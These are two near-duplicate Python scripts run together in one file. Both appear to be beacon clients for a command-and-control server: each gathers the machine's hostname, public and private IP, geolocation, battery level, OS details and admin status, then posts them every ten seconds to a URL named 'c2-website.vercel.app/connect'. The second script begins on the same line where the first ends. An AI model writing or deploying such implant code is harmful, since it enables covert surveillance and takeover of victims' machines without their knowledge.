#!/usr/bin/env python3
import requests
import socket
import psutil
import time
import platform
import os

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return 'unknown'

def get_ip():
    try:
        response = requests.get('https://api.ipify.org', timeout=5)
        return response.text.strip()
    except:
        return 'unknown'

def get_battery():
    battery = psutil.sensors_battery()
    if battery:
        return int(battery.percent)
    return None

def is_admin():
    try:
        if os.name == 'nt':
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin()
        else:
            return os.geteuid() == 0
    except:
        return False

def connect():
    name = socket.gethostname()
    public_ip = get_ip()
    private_ip = get_local_ip()
    battery = get_battery()
    os_name = platform.system()
    system_version = platform.version()
    is_root = is_admin()
    location = 'Unknown'
    try:
        loc_data = requests.get(f'http://ip-api.com/json/{public_ip}', timeout=5).json()
        city = loc_data.get('city', 'Unknown')
        country = loc_data.get('country', 'Unknown')
        location = f"{city}, {country}"
    except:
        pass
    data = {
        'name': name,
        'public_ip': public_ip,
        'private_ip': private_ip,
        'battery': battery,
        'os': os_name,
        'system_version': system_version,
        'is_root': is_root,
        'location': location
    }
    url = 'https://c2-website.vercel.app/connect'
    try:
        response = requests.post(url, json=data, timeout=10)
        print(f"Connected: {response.json()}")
    except requests.exceptions.RequestException as e:
        print(f'Failed to connect: {e}')

if __name__ == '__main__':
    connect()
    # Keep sending updates every 10 seconds
    while True:
        time.sleep(10)
        connect()#!/usr/bin/env python3
import requests
import socket
import psutil
import time
import platform
import os

def get_public_ip():
    try:
        response = requests.get('https://api.ipify.org', timeout=5)
        return response.text.strip()
    except:
        return 'unknown'

def get_private_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return 'unknown'

def get_ip_location(ip):
    try:
        response = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        data = response.json()
        if data['status'] == 'success':
            return f"{data['city']}, {data['regionName']}, {data['country']}"
        return 'Unknown'
    except:
        return 'Unknown'

def get_battery():
    battery = psutil.sensors_battery()
    if battery:
        return int(battery.percent)
    return None

def is_root():
    try:
        return os.geteuid() == 0
    except AttributeError:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0

def get_system_info():
    return {
        'os_version': platform.platform(),
        'machine': platform.machine(),
        'processor': platform.processor()
    }

def connect():
    name = socket.gethostname()
    public_ip = get_public_ip()
    private_ip = get_private_ip()
    location = get_ip_location(public_ip)
    battery = get_battery()
    os_name = platform.system()
    root = is_root()
    system_info = get_system_info()
    
    data = {
        'name': name,
        'ip': public_ip,
        'private_ip': private_ip,
        'location': location,
        'battery': battery,
        'os': os_name,
        'root': root,
        'os_version': system_info['os_version'],
        'machine': system_info['machine'],
        'processor': system_info['processor']
    }
    url = 'https://c2-website.vercel.app/connect'
    try:
        response = requests.post(url, json=data, timeout=10)
        print(f"Connected: {response.json()}")
    except requests.exceptions.RequestException as e:
        print(f'Failed to connect: {e}')

if __name__ == '__main__':
    connect()
    # Keep sending updates every 10 seconds
    while True:
        time.sleep(10)
        connect()